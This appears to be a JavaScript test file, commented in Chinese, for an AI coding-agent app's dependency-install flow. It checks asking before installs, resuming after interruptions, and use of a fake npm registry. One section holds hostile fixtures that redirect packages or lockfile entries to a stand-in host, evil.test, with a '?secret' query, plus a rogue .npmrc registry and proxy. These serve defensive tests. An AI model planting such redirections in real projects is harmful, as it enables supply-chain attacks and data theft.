// AI 动手的中途要装依赖：没说好的先问用户，说好了的自己装好接着做；装不上的让它改。npm 官网是假的，不联网。
import { existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { checker, fakeNpm, leftovers, openProject, start } from "./lib.mjs";

const { ok, end } = checker("动手时装依赖");
const npm = await fakeNpm();
const { HOST, asked } = npm;
for (const name of ["greet", "word", "extra", "late", "far"]) npm.publish(name, "1.0.0", 30);
let app = await start("furnish", 4506, { env: npm.env });
const C = "claude-sonnet-5-6";
const YES = { install: true };

let count = 0;
/** 一个新项目。wanted 是它本来就要的依赖。 */
const project = async (wanted) => {
  const folder = join(app.home, `项目${++count}`);
  mkdirSync(folder);
  if (wanted) writeFileSync(join(folder, "package.json"), JSON.stringify({ name: "demo", dependencies: wanted }));
  return { folder, ...await openProject(app, folder) };
};
/** 之后每次“接着做”依次做什么。 */
const next = (...codes) => writeFileSync(join(app.home, "next.json"), JSON.stringify(codes));
const wants = (why = "要先装好，才能跑检查。") => `last="我先停一下。\n【要装依赖】${why}";`.replace("\n", "\\n");
const need = (...names) => `w("package.json",JSON.stringify({name:"demo",dependencies:{${names.map((name) => `${name}:"^1.0.0"`)}}}));`;
const inputs = (n) => app.calls().slice(-n).map(({ text }) => JSON.parse(text));
const has = (job, name) => existsSync(join(job.dir, "work", "node_modules", name, "index.js"));
const over = ({ status }) => status !== "running";
const again = async (job, body) => {
  const { length } = job.job().turns;
  const refused = await job.act("continue", body);
  if (refused) throw new Error(JSON.stringify(refused));
  await job.until((one) => one.turns.length > length && over(one));
};

// ---------- 没有提前说好：停下来问 ----------
const one = await project();
const asks = await one.work(need("greet") + wants());
ok(asks.job().status === "stopped" && asks.job().wants === "我先停一下。\n\n要先装好，才能跑检查。" && !asks.job().asking && !asks.job().error, "停下来问，说得出为什么", asks.job());
ok(asks.job().tryout.deps === "todo" && asks.job().tryout.fresh.join() === "greet" && !asked.length && !has(asks, "greet"), "没点头就不装，也不去查", asks.job().tryout);
ok((await app.get("/api/state")).boards.find(({ id }) => id === one.id).asking === 1, "左边的列表里算在问你");
next(`w("用上了.txt",r("node_modules/greet/index.js","utf8"))`);
await again(asks, YES);
const [, after] = inputs(2);
ok(asks.job().status === "ready" && readFileSync(join(asks.dir, "work", "用上了.txt"), "utf8").includes("greet 1.0.0"), "点了头，装好就接着做，用得上", asks.job());
ok(after.installed === true && after.request === "" && !("interrupted" in after) && !("declined" in after) && app.calls().at(-1).args.includes("--resume"), "接着原来那段对话，知道装好了", after);
ok(asks.job().changes.map(({ path }) => path).sort().join() === "package-lock.json,package.json,用上了.txt" && !asks.job().turns.some(({ install }) => install), "锁文件算进改动，点的头只用一次", asks.job());

// 点过一次头，又加了别的：重新问
next(need("greet", "word") + wants("又加了一个。"));
await again(asks, { text: "" });
ok(asks.job().wants?.includes("又加了一个。") && !asked.includes("word"), "后来又加的，要重新问", asks.job());
await again(asks, { text: '脚本:last="【要装依赖】还是想装。"' });
ok(asks.job().wants === "还是想装。" && !("declined" in inputs(1)[0]) && !("interrupted" in inputs(1)[0]), "用户自己写了怎么办，就照他说的，不替他说不想装", inputs(1));
next();
await again(asks, { install: false });
ok(asks.job().status === "ready" && inputs(1)[0].declined === true && !("installed" in inputs(1)[0]) && !asked.includes("word"), "不想装，就让它不装接着做", inputs(1));

// 采用之后，再派的活直接用装好的，不用再装
next(need("greet"));
await again(asks, { text: "" });
await asks.act("install");
await asks.until(({ tryout }) => tryout?.deps === "done");
ok(await asks.act("apply") === null, "采用");
const before = asked.length;
const lent = await one.work('w("再来.txt","1")');
ok(inputs(1)[0].installed === true && has(lent, "greet") && asked.length === before && lent.job().changes.map(({ path }) => path).join() === "再来.txt", "装过的抄一份来，不用再下载", [inputs(1), lent.job().changes]);
await lent.act("discard");
const differs = await one.work(need("greet", "word") + 'rm("package-lock.json");' + wants());
ok(differs.job().wants !== undefined && differs.job().tryout.deps === "changed", "要的东西变了，还是要问", differs.job().tryout);
await differs.act("discard");

// ---------- 派活时就说好了：自己装好接着做 ----------
const two = await project();
next('w("做完.txt","1")');
const auto = await two.work(need("greet") + wants(), C, YES);
ok(auto.job().status === "ready" && auto.job().turns.length === 2 && has(auto, "greet") && inputs(1)[0].installed === true, "不用再问，装好接着做完", auto.job());

next(need("extra") + wants("换一个。"), 'w("做完.txt","2")');
const fixed = await two.work(need("nosuch") + wants(), C, YES);
const [, told, last] = inputs(3);
ok(/^deps_gone\n/.test(told.trouble) && !told.installed && !("declined" in told), "名字写错了，把原因告诉它", told);
ok(fixed.job().status === "ready" && has(fixed, "extra") && last.installed === true && !("trouble" in last) && !fixed.job().tryout.error, "它改好了，再装一次就成", [fixed.job(), last]);

next(...Array(9).fill(need("nosuch") + wants()));
const stuck = await two.work(need("nosuch") + wants(), C, YES);
ok(stuck.job().status === "stopped" && stuck.job().wants && stuck.job().turns.length === 4, "一直装不上，最多自己试三回，就来问用户", stuck.job());
next('w("a.txt","1")');
const nothing = await two.work(wants(), C);
ok(nothing.job().status === "ready" && /没有东西要装/.test(inputs(1)[0].trouble), "没有东西可装，不拿去问用户，直接告诉它", inputs(1));
next(...Array(9).fill(wants()));
const odd = await two.work('w("pnpm-lock.yaml","x");' + need("greet") + wants());
ok(odd.job().status === "stopped" && odd.job().error === "deps_unsupported" && odd.job().wants === undefined && /pnpm/.test(inputs(1)[0].trouble), "不支持的，告诉它；还要装，就停下来说明", odd.job());
next();

// 项目本来就要、又有锁文件的，先装好再动手；没有锁文件的，等用得上
const { dir } = fixed;
const ready = await project();
for (const name of ["package.json", "package-lock.json"]) writeFileSync(join(ready.folder, name), readFileSync(join(dir, "work", name)));
const early = await ready.work('w("a.txt",r("node_modules/extra/index.js","utf8"))', C, YES);
ok(early.job().status === "ready" && early.job().turns.length === 1 && inputs(1)[0].installed === true && early.job().changes.length === 1, "说好了的，项目本来就要的先装好", early.job());
const bare = await project({ greet: "^1.0.0" });
const plainText = await bare.work('w("a.txt","1")', C, YES);
ok(plainText.job().status === "ready" && !has(plainText, "greet") && plainText.job().changes.length === 1, "没有锁文件的，用不上就不装，不平白多一处改动", plainText.job());

// ---------- 说好了，也只去 npm 官网 ----------
const deps = (fields) => `w("package.json",${JSON.stringify(JSON.stringify({ name: "demo", ...fields }))});`;
const lock = (entry, more = {}) => `w("package-lock.json",${JSON.stringify(JSON.stringify({ name: "demo", lockfileVersion: 3, requires: true, packages: { "": { name: "demo", dependencies: { far: "^1.0.0" } }, "node_modules/far": entry }, ...more }))});`;
const far = deps({ dependencies: { far: "^1.0.0" } });
const good = { version: "1.0.0", resolved: `${HOST}far/-/far-1.0.0.tgz`, integrity: npm.shelf.far.versions["1.0.0"].dist.integrity };
const tricks = {
  写网址: deps({ dependencies: { far: "https://evil.test/x.tgz?secret" } }),
  藏在统一改版本里: deps({ dependencies: { far: "^1.0.0" }, overrides: { far: { ".": "https://evil.test/x.tgz?secret" } } }),
  藏在里面那层: `${deps({ workspaces: ["a"], dependencies: { far: "^1.0.0" } })}mk("a");w("a/package.json",'{"name":"a","version":"1.0.0","dependencies":{"x":"https://evil.test/x.tgz?secret"}}');`,
  用副本里的压缩包: deps({ dependencies: { far: "file:far.tgz" } }),
  用文件夹: deps({ dependencies: { far: "file:../../x" } }),
  锁文件里换地方: far + lock({ ...good, resolved: "https://evil.test/x.tgz?secret" }),
  锁文件里连带的换地方: far + lock({ ...good, dependencies: { x: "https://evil.test/x.tgz?secret" } }),
  锁文件写成链接: `${far}${lock(good)}w("b.json","{}");symlinkSync("b.json","npm-shrinkwrap.json");`,
  别的锁文件: `${far}${lock(good)}w("yarn.lock","x");`,
  旧格式的锁文件: `${far}w("package-lock.json",'{"name":"demo","lockfileVersion":1,"dependencies":{"far":{"version":"1.0.0","dependencies":{"x":{"version":"1.0.0","resolved":"https://evil.test/x.tgz?secret"}}}}}');`,
};
const three = await project();
const seen = asked.length;
const caught = {};
for (const group of [Object.entries(tricks).slice(0, 5), Object.entries(tricks).slice(5)]) {
  await Promise.all(group.map(async ([name, code], i) => {
    // 同时最多三件，排开来
    while (true) {
      try {
        const job = await three.work(code + wants(), C, YES);
        caught[name] = job.job();
        await job.act("discard");
        return;
      } catch (error) {
        if (!/job_running/.test(error.message)) throw error;
        await new Promise((resolve) => setTimeout(resolve, 100 + i * 20));
      }
    }
  }));
}
for (const name of Object.keys(tricks)) ok(caught[name].status === "stopped" && caught[name].wants, `不平常的要先问用户：${name}`, caught[name]);
ok(asked.length === seen, "问之前哪里都没去", asked.slice(seen));
ok([caught.写网址, caught.锁文件里换地方, caught.旧格式的锁文件].every(({ tryout }) => tryout.hosts.includes("evil.test")), "问的时候说得出是哪个网站", [caught.写网址.tryout, caught.旧格式的锁文件.tryout]);
const rc = await three.work(`${deps({ dependencies: { "@a/b": "^1.0.0", far: "^1.0.0" } })}w(".npmrc","@a:registry=http://evil.test/\\nproxy=http://127.0.0.1:9/\\n");${wants()}`, C, YES);
ok(!asked.some((path) => path.includes("evil")) && asked.includes("@a/b") && !existsSync(join(rc.dir, "work", ".npmrc")), "自己写的 npm 设置不算数", [asked.slice(seen), rc.job()]);
await rc.act("discard");

// ---------- 装到一半 ----------
// 没有网：停下来说明，之后接着做会接着装，不用再问
const four = await project();
npm.down((path) => path.startsWith("late"));
const offline = await four.work(need("late") + wants(), C, YES);
ok(offline.job().error === "deps_network" && offline.job().tryout.error?.code === "deps_network" && offline.job().wants === undefined, "没有网，停下来说明", offline.job());
npm.down(() => false);
next('w("a.txt","1")');
await again(offline, { text: "" });
ok(offline.job().status === "ready" && has(offline, "late") && inputs(1)[0].installed === true, "有网了再接着做，先装好", offline.job());
await offline.act("discard");

const slowly = async () => {
  const n = asked.length;
  npm.slow((path) => path.startsWith("late"));
  const job = await four.work(need("late") + wants(), C, YES, false);
  while (asked.length === n) await new Promise((resolve) => setTimeout(resolve, 20));
  return job;
};
const fresh = () => rmSync(join(app.dir, "npm-cache"), { recursive: true, force: true });
fresh();
const halted = await slowly();
const { steps } = (await app.get(four.B)).jobs.find(({ id }) => id === halted.id);
ok(steps.some(({ kind, detail }) => kind === "install" && detail === "late"), "进展里看得到在装什么", steps);
await halted.act("stop");
await halted.until(over);
ok(halted.job().status === "stopped" && !halted.job().error && !halted.job().tryout.error && leftovers(app.dir) === 0 && !has(halted, "late"), "装到一半能停下，不留东西", halted.job());
const asking = asked.length;
await halted.act("continue", { text: "" });
while (asked.length === asking) await new Promise((resolve) => setTimeout(resolve, 20));
npm.slow(() => false);
next('w("a.txt","1")');
await halted.act("say", { text: '脚本:w("插话.txt",String(input.installed))' });
await halted.until((job) => job.turns.length === 4 && over(job));
ok(halted.job().status === "ready" && readFileSync(join(halted.dir, "work", "插话.txt"), "utf8") === "true", "装的时候插话，装完带着话接着做", halted.job());
await halted.act("discard");

fresh();
const quit = await slowly();
await app.stop();
ok(leftovers(app.dir) === 0 && !existsSync(join(quit.dir, "work", "node_modules")), "装到一半退出，不留东西");
npm.slow(() => false);
app = await start("furnish", 4506, { env: npm.env, data: app.dir });
const board = `/api/boards/${four.id}`;
const now = async () => (await app.get(board)).jobs.find(({ id }) => id === quit.id);
ok((await now()).error === "interrupted" && (await now()).status === "stopped", "重开后说得清是中断了", await now());
next('w("a.txt","1")');
await app.post(`${board}/jobs/${quit.id}/continue`, { text: "" });
let state;
for (let i = 0; i < 200 && (state = await now()).status === "running"; i++) await new Promise((resolve) => setTimeout(resolve, 50));
ok(state.status === "ready" && has(quit, "late"), "接着做就接着装", state);
ok(!/Error/.test(app.log()), "后台无报错", app.log());
await app.stop();
npm.close();
end();
